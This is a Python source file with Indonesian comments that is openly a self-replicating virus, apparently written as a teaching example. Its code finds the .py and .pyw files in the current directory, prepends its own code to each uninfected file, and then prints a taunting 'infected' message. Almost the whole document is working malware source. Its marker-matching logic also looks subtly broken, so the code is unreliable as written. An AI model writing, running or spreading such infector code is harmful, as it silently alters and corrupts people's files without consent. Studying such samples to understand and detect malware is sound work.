# VIRUS SAYS HI!
# ============================================================================
# PENJELASAN: Ini adalah marker awal virus. Virus akan menggunakan marker ini
# untuk mengidentifikasi batas-batas kode yang akan direplikasi ke file lain.
# ============================================================================

import sys      # Untuk mengakses argument sistem dan file script yang sedang berjalan
import glob     # Untuk mencari file dengan pattern tertentu (*.py, *.pyw)

# ============================================================================
# STEP 1: EKSTRAKSI KODE VIRUS DARI SCRIPT SENDIRI
# ============================================================================
virus_code = []  # List untuk menyimpan kode virus yang akan direplikasi

# Buka script virus ini sendiri untuk membaca kodenya
with open(sys.argv[0], 'r') as f:  # sys.argv[0] = nama file script yang sedang dijalankan
    lines = f.readlines()           # Baca semua baris sebagai list

# Variabel flag untuk menandai apakah kita sudah menemukan marker awal virus
self_replicating_part = False

# Loop melalui setiap baris dari script virus
for line in lines:
    # Jika ditemukan marker "VIRUS SAYS HI!", mulai ekstraksi kode
    if line == "# VIRUS SAYS HI!":
        self_replicating_part = True
    
    # Jika belum menemukan marker awal, kumpulkan baris-baris ini
    if not self_replicating_part:
        virus_code.append(line)
    
    # Jika ditemukan marker akhir "VIRUS SAYS BYE!", hentikan ekstraksi
    if line == "# VIRUS SAYS BYE!\n":
        break

# ============================================================================
# STEP 2: MENCARI DAN MENGINFEKSI FILE PYTHON LAIN
# ============================================================================

# Cari semua file Python di direktori saat ini
# glob.glob('*.py')  = mencari file dengan ekstensi .py
# glob.glob('*.pyw') = mencari file dengan ekstensi .pyw (Python Windows)
python_files = glob.glob('*.py') + glob.glob('*.pyw')

# Loop melalui setiap file Python yang ditemukan
for file in python_files:
    # Buka file tersebut dan baca setiap barisnya
    with open(file, 'r') as f:
        file_code = f.readlines()

    # Variabel flag untuk mengecek apakah file sudah terinfeksi
    infected = False

    # Loop untuk memeriksa apakah marker virus sudah ada dalam file
    for line in file_code:
        if line == "# VIRUS SAYS HI!\n":
            # Jika marker ditemukan, file sudah terinfeksi
            infected = True
            break

    # Jika file belum terinfeksi, lakukan infeksi
    if not infected:
        # Buat list baru untuk kode akhir
        final_code = []
        
        # Tambahkan kode virus ke awal file
        final_code.extend(virus_code)
        
        # Tambahkan baris kosong sebagai pemisah
        final_code.extend('\n')
        
        # Tambahkan kode original dari file yang ditarget
        final_code.extend(file_code)

        # Tulis kembali ke file dengan kode virus + kode original
        with open(file, 'w') as f:
            f.writelines(final_code)

# ============================================================================
# STEP 3: MENJALANKAN PAYLOAD BERBAHAYA
# ============================================================================

# Fungsi yang berisi pesan/aksi berbahaya dari virus
def malicious_code():
    # Menampilkan pesan bahwa virus berhasil menginfeksi sistem
    print("YOU HAVE BEEN INFECTED HAHAHA !!!")

# Jalankan fungsi malicious_code untuk menampilkan pesan
malicious_code()

# ============================================================================
# MARKER AKHIR VIRUS
# ============================================================================
# Ini adalah marker penutup untuk menandai akhir dari kode virus.
# Virus akan berhenti ekstraksi kode pada baris ini.
# VIRUS SAYS BYE!